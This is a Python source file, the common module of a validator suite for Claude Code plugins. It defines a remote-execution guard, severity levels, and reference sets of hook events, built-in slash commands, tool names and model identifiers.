#!/usr/bin/env python3
"""
Claude Plugins Validation - Common Module

Shared validation infrastructure for all Claude Code plugin validators.
This module contains:
- Type definitions (Level, ValidationResult, ValidationReport)
- Common constants (tools, models, security patterns)
- Utility functions (scoring, formatting, exit codes)

All individual validators should import from this module to ensure consistency.
"""

from __future__ import annotations

import ast
import base64 as _rc68_base64
import binascii as _rc68_binascii
import contextlib
import fnmatch
import functools
import getpass
import json
import os
import posixpath
import re
import stat
import subprocess
import sys
import threading
from collections.abc import Collection, Iterator, Mapping, Sequence
from dataclasses import dataclass, field
from pathlib import Path
from typing import Any, Callable, Literal, NamedTuple

from cpv_launch_hint import cpv_run_command
from cpv_surface_class import INSTRUCTION_LOADABLE_BASENAMES

# =============================================================================
# Remote Execution Guard
# =============================================================================


def check_remote_execution_guard() -> None:
    """Abort if running from an unanchored remote location without the
    remote_validation.py launcher.

    Rationale
    ---------
    Validation scripts are designed to be invoked from either:

      (a) A development checkout of the CPV repo (cwd == scripts_dir_parent).
      (b) A PINNED, INSTALLED Claude Code plugin
          (`$CLAUDE_PLUGIN_ROOT/scripts/`) — the canonical path for slash-
          command and agent invocation.
      (c) The `remote_validation.py` launcher (which sets
          `CPV_REMOTE_VALIDATION=1` and handles environment isolation).

    Case (b) is the NORMAL path when a user runs `/cpv-validate-local-scope`
    or any CPV slash command — Claude Code sets `CLAUDE_PLUGIN_ROOT` to the
    installed plugin's directory and invokes the script from there. Treating
    this as "remote" was a v2.20.x false-positive that forced users into an
    undocumented env-var bypass.

    The guard fires ONLY when the scripts directory is in a bona-fide
    ephemeral location (uvx temp env, pipx venv) OR in a plugin cache that
    is NOT the one the current invocation advertises via `CLAUDE_PLUGIN_ROOT`.
    """
    if os.environ.get("CPV_REMOTE_VALIDATION") == "1":
        return  # Running via remote_validation.py — isolation is set up

    scripts_dir = os.path.dirname(os.path.abspath(__file__))

    # Case (b): slash-command / agent invocation — CLAUDE_PLUGIN_ROOT is set
    # by Claude Code and points to the installed plugin. If the running
    # scripts directory is inside that plugin root, trust it: the plugin is
    # pinned, version-locked, and already sandboxed by Claude Code's plugin
    # system. No isolation guard is required.
    claude_plugin_root = os.environ.get("CLAUDE_PLUGIN_ROOT")
    if claude_plugin_root:
        try:
            scripts_path = Path(scripts_dir).resolve()
            plugin_root_path = Path(claude_plugin_root).resolve()
            # str.startswith is fine here — both paths are resolved absolutes.
            if str(scripts_path).startswith(str(plugin_root_path) + os.sep) or str(scripts_path) == str(
                plugin_root_path
            ):
                return
        except (OSError, ValueError):
            pass

    cwd = os.getcwd()

    # Remaining remote-execution indicators — uvx/pipx temp envs only.
    # Plugin cache paths are INTENTIONALLY not listed here anymore: when the
    # plugin is invoked via its slash command, CLAUDE_PLUGIN_ROOT catches
    # the case above; when invoked via `uv run --from /path/to/cache/...`
    # without CLAUDE_PLUGIN_ROOT set, the cwd check below catches it.
    ephemeral_indicators = [
        "/uv/tools/",  # uvx temp environment
        "/pipx/venvs/",  # pipx environment
    ]

    is_remote = any(indicator in scripts_dir for indicator in ephemeral_indicators)

    # Also detect: scripts dir is not under or above the current working
    # directory. This catches stale plugin-cache invocations where
    # CLAUDE_PLUGIN_ROOT is not set (e.g. a user manually running the script
    # from an old cache copy via `python3 ~/.claude/plugins/cache/.../x.py`).
    if not is_remote:
        try:
            scripts_path = Path(scripts_dir).resolve()
            cwd_path = Path(cwd).resolve()
            is_remote = not (
                str(scripts_path).startswith(str(cwd_path)) or str(cwd_path).startswith(str(scripts_path.parent))
            )
        except (ValueError, OSError):
            pass

    if is_remote:
        script_name = os.path.basename(sys.argv[0])
        alias = script_name.replace(".py", "")
        # Strip optional `validate_` / `manage_` prefix to suggest the short
        # alias the launcher's --help advertises (e.g. `plugin` instead of
        # `validate_plugin`). Both forms resolve, but the short form is the
        # documented default.
        short_alias = alias
        for prefix in ("validate_", "manage_"):
            if alias.startswith(prefix):
                short_alias = alias[len(prefix) :]
                break
        # `validate_skill_comprehensive` → `skill` (special case — the file
        # name carries the historical `_comprehensive` suffix).
        if alias == "validate_skill_comprehensive":
            short_alias = "skill"
        print(
            f"ERROR: {script_name} is being run from a remote location without "
            f"the environment isolation launcher.\n\n"
            f"When running CPV scripts remotely (from uvx, pipx, or a plugin "
            f"cache WITHOUT the CLAUDE_PLUGIN_ROOT env var set), you MUST use "
            f"remote_validation.py to prevent the target's local config files "
            f"from interfering with validation.\n\n"
            f"If you are invoking via a Claude Code slash command, your plugin "
            f"is out of date — upgrade with `/plugin update "
            f"claude-plugins-validation@emasoft-plugins`.\n\n"
            f"Instead of:\n"
            f"  python3 {scripts_dir}/{script_name} /path/to/target\n\n"
            f"Use the canonical launcher invocation (with environment isolation):\n"
            f'  CLAUDE_PRIVATE_USERNAMES="$(whoami)" {cpv_run_command("remote_validation.py", short_alias)} /path/to/target\n\n'
            f"Or with the full alias (also works):\n"
            f"  python3 {scripts_dir}/remote_validation.py {alias} /path/to/target",
            file=sys.stderr,
        )
        sys.exit(1)


def launcher_epilog(short_alias: str) -> str:
    """Standard argparse epilog that points users at the canonical launcher.

    Every CPV validator/manager script should include this in its
    ArgumentParser:

        parser = argparse.ArgumentParser(
            ...,
            epilog=launcher_epilog("plugin"),
            formatter_class=argparse.RawDescriptionHelpFormatter,
        )

    The epilog tells users that the canonical way to run this script —
    especially when invoked from the plugin cache or via a Claude Code
    slash command — is through `remote_validation.py <alias>`. Direct
    invocation works only from a CPV development checkout.
    """
    return (
        "Canonical invocation (always via the launcher — environment isolation):\n"
        f'  CLAUDE_PRIVATE_USERNAMES="$(whoami)" {cpv_run_command("remote_validation.py", short_alias)} <target>\n\n'
        "Direct invocation of this script is supported ONLY from a CPV development\n"
        "checkout. From the plugin cache (or any remote location without\n"
        "CLAUDE_PLUGIN_ROOT set), the environment-isolation guard refuses with a\n"
        "'remote location' error — use the launcher instead.\n\n"
        "Run `remote_validation.py --help` to see all available aliases."
    )


# =============================================================================
# Tool Resolution: local install → remote runner fallback (via smart_exec)
# =============================================================================


def resolve_tool_command(tool_name: str) -> list[str] | None:
    """Resolve a linting tool to its executable command prefix.

    Uses smart_exec's tool database and executor detection to find
    the best way to run the tool: local install first, then remote
    execution via uvx, bunx, npx, pnpm dlx, yarn dlx, deno, docker, etc.

    Supports 25+ tools across Python, Node, Deno, native, and PowerShell
    ecosystems. See smart_exec.py for the full TOOL_DB and PRIORITY tables.

    Returns:
        Command prefix as list (e.g. ["uvx", "ruff@latest"]) or None if
        no suitable executor is available on this system.
    """
    from smart_exec import choose_best, detect_executors, resolve_tool

    spec = resolve_tool(tool_name)
    executors = detect_executors()
    try:
        argv, _ = choose_best(spec, [], executors)
        return argv
    except RuntimeError:
        return None


# =============================================================================
# Type Definitions
# =============================================================================

# Validation result severity levels (uppercase for consistency)
# Hierarchy: CRITICAL > MAJOR > MINOR > NIT > WARNING > INFO > PASSED
# - CRITICAL/MAJOR/MINOR: always block validation (non-zero exit code)
# - NIT: blocks only in --strict mode
# - WARNING: never blocks, always reported (security advisories, best practices)
# - INFO: informational only, shown in verbose mode
# - PASSED: check passed, shown in verbose mode
Level = Literal["CRITICAL", "MAJOR", "MINOR", "NIT", "WARNING", "INFO", "PASSED"]

# =============================================================================
# Exit Codes
# =============================================================================

EXIT_OK = 0  # All checks passed (or only WARNING/INFO/PASSED)
EXIT_CRITICAL = 1  # CRITICAL issues found
EXIT_MAJOR = 2  # MAJOR issues found
EXIT_MINOR = 3  # MINOR issues found
EXIT_NIT = 4  # NIT issues found (only in --strict mode)

# =============================================================================
# Severity Level Constants (L1-L10 Alternative System)
# =============================================================================

# L1-L10 severity levels with confidence thresholds
# This alternative system maps numeric severity to confidence levels
SEVERITY_L1 = 1  # Low severity, confidence > 0.7
SEVERITY_L2 = 2  # Low severity, confidence > 0.7
SEVERITY_L3 = 3  # Low severity, confidence > 0.7
SEVERITY_L4 = 4  # Medium severity, confidence > 0.85
SEVERITY_L5 = 5  # Medium severity, confidence > 0.85
SEVERITY_L6 = 6  # Medium severity, confidence > 0.85
SEVERITY_L7 = 7  # High severity, confidence > 0.95
SEVERITY_L8 = 8  # High severity, confidence > 0.95
SEVERITY_L9 = 9  # High severity, confidence > 0.95
SEVERITY_L10 = 10  # Critical severity, confidence > 0.99


def severity_to_level(severity: int) -> Level:
    """Convert L1-L10 severity to standard Level.

    Args:
        severity: Numeric severity (1-10)

    Returns:
        Corresponding Level (CRITICAL, MAJOR, MINOR, NIT, WARNING, INFO)
    """
    if severity >= SEVERITY_L10:
        return "CRITICAL"
    elif severity >= SEVERITY_L7:
        return "MAJOR"
    elif severity >= SEVERITY_L4:
        return "MINOR"
    elif severity == SEVERITY_L3:
        return "NIT"
    elif severity == SEVERITY_L2:
        return "WARNING"
    else:
        return "INFO"


def level_to_severity(level: Level) -> int:
    """Convert standard Level to L1-L10 severity (midpoint of range).

    Args:
        level: Standard Level type

    Returns:
        Corresponding severity number (1-10)
    """
    mapping = {
        "CRITICAL": SEVERITY_L10,
        "MAJOR": SEVERITY_L8,
        "MINOR": SEVERITY_L5,
        "NIT": SEVERITY_L3,
        "WARNING": SEVERITY_L2,
        "INFO": SEVERITY_L1,
        "PASSED": SEVERITY_L1,
    }
    return mapping.get(level, SEVERITY_L1)


# =============================================================================
# Hook Event Types
# =============================================================================

# All valid hook event types in Claude Code (aligned with v2.1.121).
# `Setup` is a CURRENT event (hooks.md ### Setup — fires on
# --init-only/--init/--maintenance); it is subject to the command/mcp_tool-only
# gating because it fires before MCP servers connect.
VALID_HOOK_EVENTS = {
    "PreToolUse",
    "PostToolUse",
    "PostToolUseFailure",
    "PermissionRequest",
    "UserPromptSubmit",
    "UserPromptExpansion",  # v2.1.121 era — fires when slash/MCP-prompt expands
    "PostToolBatch",  # v2.1.121 era — after parallel tool batch resolves
    "Notification",
    "Stop",
    "SubagentStop",
    "SubagentStart",
    "SessionStart",
    "SessionEnd",
    "PreCompact",
    "PostCompact",  # v2.1.76 — fires after compaction completes
    "Setup",  # current event (hooks.md ### Setup); command/mcp_tool-only gating
    "TeammateIdle",
    "TaskCompleted",
    "ConfigChange",
    "WorktreeCreate",
    "WorktreeRemove",
    "InstructionsLoaded",
    "Elicitation",  # v2.1.76 — intercept MCP elicitation requests
    "ElicitationResult",  # v2.1.76 — intercept elicitation responses
    "StopFailure",  # v2.1.78 — fires when turn ends due to API error (rate limit, auth failure)
    "CwdChanged",  # v2.1.83 — fires when working directory changes (e.g. direnv)
    "FileChanged",  # v2.1.83 — fires when watched files change
    "TaskCreated",  # v2.1.84 — fires when a task is created via TaskCreate tool
    "PermissionDenied",  # v2.1.89 — fires when auto mode classifier denies a tool call
    "MessageDisplay",  # v2.1.152 — transform/hide assistant message text as displayed (hookSpecificOutput.displayContent)
    "DirectoryAdded",  # v2.1.219 — fires after /add-dir or the SDK register_repo_root registers a working dir mid-session
    "PreModelSwitch",  # CC v2.1.251 — runs before a requested model switch; can block/ask/allow
    "PostModelSwitch",  # CC v2.1.251 — runs after the session's model changes; cannot block
}

# =============================================================================
# Hook type allowlist + per-event compatibility matrix (v2.1.118+ added mcp_tool)
# =============================================================================
#
# 5 hook types defined by hooks.md:
#   command  — exec a process; stdout becomes hook output
#   http     — POST JSON to a URL
#   mcp_tool — invoke a tool on a connected MCP server (v2.1.118+)
#   prompt   — synthesize a prompt response without executing code
#   agent    — dispatch to a sub-agent
#
# Not every event accepts every type. This module is the SINGLE SOURCE OF
# TRUTH for the per-event hook-type matrix — validate_hook.py imports the two
# sets below (aliased to COMMAND_STRICT_EVENTS / COMMAND_ONLY_EVENTS) rather
# than keeping its own copy, so the two can never drift again.
#
# Three tiers (per hooks.md "Prompt-based hooks" + the v2.1.142 changelog
# "configuring a prompt- or agent-type hook for SessionStart/Setup/
# SubagentStart now shows a clear 'use a command-type hook instead' error"):
#   tier 3 — HOOK_EVENTS_COMMAND_ONLY (SessionStart, Setup): fire BEFORE MCP
#            servers connect → only `command` + `mcp_tool`.
#   tier 2 — HOOK_EVENTS_NO_PROMPT_OR_AGENT: support command/http/mcp_tool but
#            NOT prompt/agent (Claude Code rejects those at load time).
#   tier 1 — everything else (tool events, UserPromptSubmit/Expansion, and the
#            Stop family incl. Stop/SubagentStop/PermissionDenied/TeammateIdle/
#            TaskCreated): the full 5-type set, prompt/agent INCLUDED.

VALID_HOOK_TYPES: frozenset[str] = frozenset({"command", "http", "mcp_tool", "prompt", "agent"})

# Tier 3 — events that fire BEFORE MCP servers connect: only command + mcp_tool.
HOOK_EVENTS_COMMAND_ONLY: frozenset[str] = frozenset({"SessionStart", "Setup"})

# Tier 2 — events that support command/http/mcp_tool but NOT prompt/agent.
# This is the EXACT set hooks.md lists; it MUST stay identical to
# validate_hook.COMMAND_ONLY_EVENTS (which now imports this very set).
# PermissionDenied and TeammateIdle are deliberately NOT here — hooks.md
# groups them with the Stop family (tier 1, all five types), and
# test_prompt_on_tier1_event_is_accepted pins that they ACCEPT prompt/agent.
# An earlier copy of this set wrongly included them, contradicting the
# corrected validate_hook.py — that drift is what this consolidation removes.
HOOK_EVENTS_NO_PROMPT_OR_AGENT: frozenset[str] = frozenset(
    {
        "ConfigChange",
        "CwdChanged",
        "Elicitation",
        "ElicitationResult",
        "FileChanged",
        "InstructionsLoaded",
        "Notification",
        "PostCompact",
        "PreCompact",
        "PreModelSwitch",  # CC v2.1.251 — "runs command, http, and mcp_tool hooks only"
        "SessionEnd",
        "StopFailure",
        "SubagentStart",
        "WorktreeCreate",
        "WorktreeRemove",
    }
)

# Events that support prompt but NOT agent hooks. hooks.md L3507 (CC v2.1.280):
# "`PermissionRequest` supports `command`, `http`, `mcp_tool`, and `prompt` hooks
# but not `agent` hooks. If you configure an agent hook on this event, Claude
# Code skips it". The agent hook is dead config, so it is reported, not ignored.
HOOK_EVENTS_NO_AGENT: frozenset[str] = frozenset({"PermissionRequest"})

# TRDD-K7UDCVTD: regex source for `${CLAUDE_PLUGIN_ROOT<op><word>}`, where <op> is
# `-`, `:-`, `?`, `:?`, `=` or `:=`. All six expand to the plugin root when the
# variable is set, which it always is in a hook. `+` and `:+` expand to <word>
# instead and are deliberately absent. <word> may hold one nested `${...}` (a
# default such as `${PWD}`): stopping at the first `}` made both readers miss it.
# Shared by validate_hook and validate_xref so the two cannot drift apart.
PLUGIN_ROOT_OPERATOR_FORM = r"\$\{CLAUDE_PLUGIN_ROOT:?[-?=](?:[^{}]|\{[^{}]*\})*\}"


def hook_types_allowed_for_event(event: str) -> frozenset[str]:
    """Return the allowed hook types for the given event name.

    Single source of truth for the per-event type matrix (validate_hook.py
    reuses the underlying sets). Per hooks.md + the v2.1.142 changelog:
    - SessionStart / Setup: only `command` and `mcp_tool` (servers not yet connected).
    - Tier-2 lifecycle events (CwdChanged, ConfigChange, Notification, etc.):
      command/http/mcp_tool but NOT prompt/agent.
    - PermissionRequest (CC v2.1.280, hooks.md L3507): everything but `agent`.
    - Everything else — tool events, UserPromptSubmit/Expansion, and the Stop
      family (Stop/SubagentStop/PermissionDenied/TeammateIdle/TaskCreated):
      the full 5-type set, prompt/agent included.
    """
    if event in HOOK_EVENTS_COMMAND_ONLY:
        return frozenset({"command", "mcp_tool"})
    if event in HOOK_EVENTS_NO_PROMPT_OR_AGENT:
        return frozenset({"command", "http", "mcp_tool"})
    if event in HOOK_EVENTS_NO_AGENT:
        return VALID_HOOK_TYPES - {"agent"}
    return VALID_HOOK_TYPES


# =============================================================================
# Common Constants
# =============================================================================

# Valid context values for agents and skills. Official spec only lists "fork".
VALID_CONTEXT_VALUES = {"fork"}

# Valid permission-mode values, used by agent frontmatter ``permissionMode``
# and by settings ``permissions.defaultMode`` (permission-modes.md L17-22).
# The same values apply to both surfaces — single source of truth.
# ``manual`` was added in Claude Code v2.1.200 (defaultMode / --permission-mode).
VALID_PERMISSION_MODES: frozenset[str] = frozenset(
    {
        "default",
        "acceptEdits",
        "plan",
        "auto",
        "dontAsk",
        "bypassPermissions",
        "manual",
    }
)

# Built-in agent types provided by Claude Code (sub-agents.md L29-74).
# NOTE: validate_xref.py keeps its own normalized `BUILTIN_AGENTS` for the
# ghost-dispatch detector — keep the two in sync when Claude Code adds a built-in.
BUILTIN_AGENT_TYPES = {
    "Explore",
    "Plan",
    "general-purpose",
    "statusline-setup",
    "Claude Code Guide",
    # Agent-tool forked subagent (gated by CLAUDE_CODE_FORK_SUBAGENT): inherits
    # the parent conversation, has no agents/fork.md by design — never a ghost.
    "fork",
    # 2026-09-28 docs-drift sync — sub-agents.md "Other" built-ins table lists
    # the catch-all `claude` agent and the docs-guide agent under the
    # `name`-column spellings `claude` / `claude-code-guide`. The display form
    # "Claude Code Guide" is kept above: existing consumers (spawnable-tool
    # checks in validate_agent.py) accept it today, and the doc's own
    # case-insensitive resolver means both spellings resolve.
    "claude",
    "claude-code-guide",
}

# Bundled slash commands shipped by Claude Code (v2.1.121).
# Plugin-shipped commands matching one of these names create a UI collision —
# the namespaced form `/<plugin>:<name>` is the documented workaround.
BUILTIN_SLASH_COMMANDS: frozenset[str] = frozenset(
    {
        # Core session / context
        "clear",
        "rename",
        "resume",
        "compact",
        "context",
        "rewind",
        "memory",
        "recap",
        # Auth + status
        "login",
        "logout",
        "config",
        "doctor",
        "model",
        "effort",
        "init",
        # Cost / usage
        "usage",
        "cost",
        "stats",
        "extra-usage",
        # UI / view
        "tui",
        "focus",
        "skills",
        "color",
        "theme",
        "less-permission-prompts",
        # Tool / MCP
        "mcp",
        "plugin",
        "review",
        "security-review",
        # Loops + automation (v2.1.105 alias)
        "loop",
        "proactive",
        # Code-review + agent loops (v2.1.111+)
        "ultrareview",
        # Worktree + nav (v2.1.83+)
        "add-dir",
        "status",
        "permissions",
        "permission-mode",
        # Setup wizards
        "setup-vertex",
        "setup-bedrock",
        "setup-token",
        "terminal-setup",
        # Misc
        "release-notes",
        "feedback",
        "bug",
        "help",
        "exit",
        "quit",
        # Background sessions / forking / side-questions (v2.1.211/.212)
        "fork",  # v2.1.212 — copy the conversation into a new background session
        "subtask",  # v2.1.212 — the in-session subagent /fork used to launch
        "background",  # park the session as a background agent
        "btw",  # v2.1.212 — reopen the side-question panel
        "usage-credits",  # v2.1.211 — usage-credit request to org admins
        # Review skills exposed as invocable commands (v2.1.215)
        "verify",  # v2.1.215 — invoke the verify skill
        "code-review",  # v2.1.215 — invoke the code-review skill
        # ── v2.1.236–240 sync: 62-name backfill from commands.md ──────────────
        # This set had 53 entries against the doc's 108, so a plugin shipping
        # `commands/plan.md`, `commands/run.md`, `commands/diff.md`, … collided
        # with a built-in and CPV said nothing. A FALSE NEGATIVE, and the one
        # direction that matters here: the collision WARNING exists precisely
        # because the bare `/name` form resolves to the built-in, so the
        # plugin's command is the one that silently never runs.
        #
        # Found only by disproving a grep-miss: a search for
        # `BUILTIN_COMMAND|RESERVED_COMMAND|builtin_commands` returned nothing
        # and was briefly read as "CPV has no such check" — the constant is
        # named BUILTIN_SLASH_COMMANDS. A grep that misses is not an absence.
        #
        # Bundled SKILLS exposed as slash commands are included: they collide
        # identically, and commands.md lists them in the same table.
        "advisor",
        "agents",
        "artifacts",
        "auto-mode-setup",
        "autocompact",
        "autofix-pr",
        "batch",
        "branch",
        "cd",
        "chrome",
        "claude-api",  # v2.1.239 — gained an `upgrade` subcommand
        "copy",
        "dataviz",
        "debug",
        "deep-research",
        "design-login",
        "design-sync",
        "desktop",
        "diff",
        "export",
        "fast",
        "fewer-permission-prompts",  # supersedes the older `less-permission-prompts` spelling
        "goal",
        "heapdump",
        "hooks",
        "ide",
        "import",
        "insights",
        "install-github-app",
        "install-slack-app",
        "keybindings",
        "list-agents",  # v2.1.239 — now also lists agent-team teammates
        "mobile",
        "passes",
        "plan",
        "powerup",
        "pr-comments",
        "privacy-settings",
        "radio",
        "reload-plugins",
        "reload-skills",
        "remote-control",
        "remote-env",
        "run",
        "run-skill-generator",
        "sandbox",
        "schedule",
        "scroll-speed",
        "simplify",
        "statusline",
        "stickers",
        "stop",
        "tasks",
        "team-onboarding",
        "teleport",
        "ultraplan",
        "upgrade",
        "vim",
        "voice",
        "web-setup",
        "workflows",
        # CC spec sync v2.1.241–246 (commands.md). One genuinely new command
        # plus the documented ALIASES, which the previous pass missed because it
        # read only column 1 — an alias a user types is not a typo, so leaving
        # it out would warn on a working command.
        "rate-limit-options",
        # CC spec sync v2.1.258–281: the five names commands.md's "All commands"
        # table carries that this set lacked (mechanical set-diff over column 1).
        # A plugin shipping commands/<one of these>.md collides with the built-in.
        "output-style",  # v2.1.269 — list/switch output styles
        "skill-doctor",  # v2.1.261 — unused-skill context report
        "slides",  # v2.1.265+ — bundled Claude Slides skill exposed as a command (commands.md:142)
        "update-config",  # bundled skill exposed as a command
        "workflow-authoring",  # v2.1.248 — bundled Workflow-script reference skill
        "design",
        "adddir",  # alias of /add-dir
        "allowed-tools",  # alias of /permissions
        "android",  # alias of /mobile
        "ios",  # alias of /mobile
        "app",
        "bashes",
        "bg",
        "checkpoint",  # alias pair with /undo
        "undo",
        "checkup",
        "continue",
        "new",  # alias pair with /reset (both highlight /clear)
        "reset",
        "peers",  # v2.1.224+
        "rc",  # alias of /remote-control
        "routines",
        "settings",
        "share",
        "tp",  # alias of /teleport
        # NOT removed although absent from today's commands.md: `extra-usage`,
        # `less-permission-prompts`, `permission-mode`, `proactive`, `quit`,
        # `setup-token`. Retained-legacy precedent (MultiEdit / SlashCommand in
        # VALID_TOOLS): a name leaving the doc table is not proof the runtime
        # dropped it, and keeping a stale name only over-warns on a collision,
        # whereas dropping a live one under-warns. Asymmetric, so retain.
        # CC v2.1.282–287 sync (commands.md All-commands table): three
        # documented built-ins absent from the set — a plugin shipping a
        # command with one of these names collides with the built-in.
        "plugin-authoring",  # v2.1.287 new built-in mod skill (commands.md:119)
        "artifact-capabilities",  # commands.md:55 bundled skill
        "artifact-diagramming",  # commands.md:56 (CC v2.1.221+)
    }
)

# Semantic version pattern for marketplace version fields
SEMVER_PATTERN = re.compile(r"^\d+\.\d+\.\d+(-[a-zA-Z0-9.]+)?(\+[a-zA-Z0-9.]+)?$")

# =============================================================================
# settings.json::extraKnownMarketplaces source types (v2.1.80+)
#
# NOTE: These are MARKETPLACE-level sources used inside
#     settings.json -> extraKnownMarketplaces -> <name> -> source
# They are DIFFERENT from the per-plugin sources allowed inside a
# marketplace.json file (see validate_marketplace.py::VALID_SOURCE_TYPES).
# The "settings" source is only valid here — it lets a user declare an
# inline marketplace with its plugin list embedded directly in settings.json.
# =============================================================================
VALID_SETTINGS_SOURCE_TYPES = {
    "github",
    "url",
    "git-subdir",  # CPV legacy alias — docs use {source: "git", path: ...} instead
    "npm",
    "settings",  # inline marketplace defined in same settings.json
    "git",  # generic git URL (less common than github)
    "directory",  # dev-only: local filesystem path
    "file",  # v2.1.98+ — absolute path to a marketplace.json file
    "hostPattern",  # v2.1.98+ — regex pattern matching marketplace host
    "pathPattern",  # v2.1.98+ — regex pattern matching filesystem path (self-hosted git)
}

# Required fields per settings-level source type.
# Each set is the minimum set of keys the source object MUST contain.
SETTINGS_SOURCE_REQUIRED_FIELDS: dict[str, set[str]] = {
    "github": {"repo"},
    "url": {"url"},
    "git-subdir": {"url", "path"},
    "npm": {"package"},
    "settings": {"name", "plugins"},
    "git": {"url"},
    "directory": {"path"},
    "file": {"path"},  # v2.1.98+
    "hostPattern": {"hostPattern"},  # v2.1.98+
    "pathPattern": {"pathPattern"},  # v2.1.98+
}

# =============================================================================
# strictKnownMarketplaces: an allowlist of marketplace identities used to
# LOCK DOWN which marketplaces a managed Claude Code install may load from.
# Per plugin-marketplaces.md:625-669 the allowed source-shape enumeration is
# INTENTIONALLY NARROWER than extraKnownMarketplaces:
#   - github:      {source: "github", repo: "owner/name"}
#   - url:         {source: "url", url: "https://..."}
#   - hostPattern: {source: "hostPattern", hostPattern: "<regex>"}
#   - pathPattern: {source: "pathPattern", pathPattern: "<regex>"}
# Using any other type (npm, git, git-subdir, settings, file, directory)
# here is accepted by CPV's broader VALID_SETTINGS_SOURCE_TYPES set but
# rejected at runtime by Claude Code — hence a MAJOR finding.
# =============================================================================
STRICT_KNOWN_MARKETPLACES_ALLOWED_SOURCE_TYPES: frozenset[str] = frozenset(
    {
        "github",
        "url",
        "hostPattern",
        "pathPattern",
    }
)

# Valid tool names for Claude Code agents
VALID_TOOLS = {
    "Read",
    "Write",
    "Edit",
    "Bash",
    "Grep",
    "Glob",
    "WebFetch",
    "WebSearch",
    "Task",  # Legacy alias for Agent — still accepted
    "NotebookEdit",
    "Skill",
    "AskUserQuestion",
    "EnterPlanMode",
    "ExitPlanMode",
    "EnterWorktree",
    "ExitWorktree",  # v2.1.72
    # v2.1.268: TaskCreate/TaskUpdate/TaskList/TaskGet (and TodoWrite below) are
    # offered ONLY on Claude 3.x, Opus 4.0–4.7, Sonnet 4.0–4.6 and Haiku 4.5;
    # every other model needs an opt-in (CLAUDE_CODE_ENABLE_TODO_TOOLS=1 or an
    # --allowedTools naming one). They stay VALID here — availability is a
    # runtime/model property CPV cannot know — but validate_agent emits an INFO
    # so authors targeting new models learn the tool may be absent.
    "TaskCreate",
    "TaskUpdate",
    "TaskList",
    "TaskGet",
    "TaskStop",
    # CC v2.1.277 REMOVED TaskOutput (tools-reference still lists it as "Deprecated",
    # so docs and changelog disagree). Kept VALID so validate_agent/skill emit the
    # targeted "removed" WARNING instead of a generic unknown-tool finding.
    "TaskOutput",  # removed v2.1.277 — read the task's output file with Read instead
    "ToolSearch",
    "MultiEdit",  # [legacy — emits WARNING] not in current tools-reference spec
    "Notebook",  # [legacy — emits WARNING] not in current tools-reference spec
    "TodoRead",  # [legacy — emits WARNING] not in current tools-reference spec
    "TodoWrite",  # disabled by default in favor of the Task tools (tools-reference); absent on new models per the v2.1.233 gating above
    "CronCreate",  # v2.1.71
    "CronDelete",  # v2.1.71
    "CronList",  # v2.1.71
    "LSP",
    "Agent",
    "Monitor",  # v2.1.98 — run command in background, feed each output line to Claude (same permissions as Bash)
    "Workflow",  # v2.1.147 — multi-agent orchestration across background agents; off by default (CLAUDE_CODE_WORKFLOWS=1); see /workflows
    "PowerShell",  # v2.1.84 — Windows opt-in preview (CLAUDE_CODE_USE_POWERSHELL_TOOL=1)
    "ListMcpResourcesTool",  # Lists MCP server resources
    "ReadMcpResourceTool",  # Reads a specific MCP resource by URI
    "SendMessage",  # Agent teams — message teammates or resume subagents
    "ListAgents",  # v2.1.224 — lists SendMessage-reachable agents/sessions (tools-reference; cross-session messaging)
    # NOTE: TeamCreate/TeamDelete were REMOVED in v2.1.178 — they are no longer
    # in the tools-reference table; the only agent-team tool that remains is
    # SendMessage. Listing them would let a stale plugin pass validation while
    # referencing tools the runtime no longer provides.
    "Artifact",  # Team/Enterprise — publishes an HTML/MD artifact (tools-reference)
    "RemoteTrigger",  # Routines — backs /schedule (tools-reference)
    "ScheduleWakeup",  # self-paced /loop — reschedules; surfaces session_crons in Stop input (tools-reference)
    "ShareOnboardingGuide",  # uploads ONBOARDING.md; backs /team-onboarding (tools-reference)
    "WaitForMcpServers",  # v2.1.142 — waits for connecting MCP servers (tools-reference)
    "ReportFindings",  # v2.1.196 — structured code-review findings (tools-reference)
    "SendUserFile",  # sends a session file to the user with an optional caption (tools-reference)
    "SendFeedback",  # v2.1.238 — drafts a Claude Code feedback report for the user to review (tools-reference)
    # `PushNotification` was previously carried on an UNVERIFIED rationale (a note here
    # claimed it was absent from tools-reference and asked for a revisit). Re-checked
    # against the live tools-reference table: it IS enumerated there. Note resolved.
    "PushNotification",
    "SlashCommand",  # [legacy — emits WARNING] dropped from the tools-reference table by v2.1.235
    "MCPSearch",  # [legacy — emits WARNING] dropped from the tools-reference table by v2.1.235
    "EndConversation",  # v2.1.214 — end a session with an abusive user / jailbreak attempt (tools-reference)
    "SubagentHandback",  # v2.1.271 — auto-mode subagent reports back via a classifier-reviewed call (tools-reference L53)
    # NOTE: "Workflow" is defined once above (after "Monitor"); a second entry here
    # was a redundant duplicate with a conflicting version annotation (audit b07).
}

# Valid model short names for agents (v2.1.74+: full model IDs also accepted)
# sub-agents doc "Choose a model": sonnet / opus / haiku / fable / full-id / inherit.
VALID_MODELS = {"haiku", "sonnet", "opus", "fable", "inherit"}

# Valid effort levels for agents (v2.1.78+) and skills (v2.1.80+).
# - "low"/"medium"/"high": supported on all models per cli-reference.md --effort.
# - "xhigh": v2.1.111+ Opus 4.7 only (skills.md L192, sub-agents.md L244).
# - "max": Opus 4.6 legacy — still accepted, upgraded to Opus on request.
VALID_EFFORT_VALUES = {"low", "medium", "high", "xhigh", "max"}

# Regex for full model IDs like claude-opus-5, claude-sonnet-4-6, claude-haiku-4-5-20251001.
# The family list is ENUMERATED on purpose: a generic `\w+` would accept a hallucinated
# `claude-gpt-4`, and rejecting that is the whole point of this check — so widen it by
# adding a real family, never by loosening the alternation. `fable` was added for Claude
# Fable 5 (`claude-fable-5`, CC v2.1.170); VALID_MODELS already carried the short alias,
# so only the FULL-ID spelling was being rejected. CC v2.1.257 made `claude-fable-5-1`
# (Fable 5.1, now the default `fable` alias target) a valid full model ID too — the
# `\d[\w.-]*` tail already matches the extra `-1` version segment, so no regex change
# was needed; this comment plus its test just record that the sync was verified.
_FULL_MODEL_ID_RE = re.compile(r"^claude-(?:opus|sonnet|haiku|fable)-\d[\w.-]*(?:\[1m\])?$")

# Short aliases with optional [1m] suffix: opus, sonnet[1m], haiku, fable, etc.
# `best` (model-config.md L34/L342, v2.1.205) is a first-class alias — "Fable 5
# where available, else latest Opus" — usable as a `model` setting, just like
# `default`/`opusplan`. It is an ALIAS, not a base model, so it lives only here
# in the regex and is deliberately NOT added to VALID_MODELS (the base-model set).
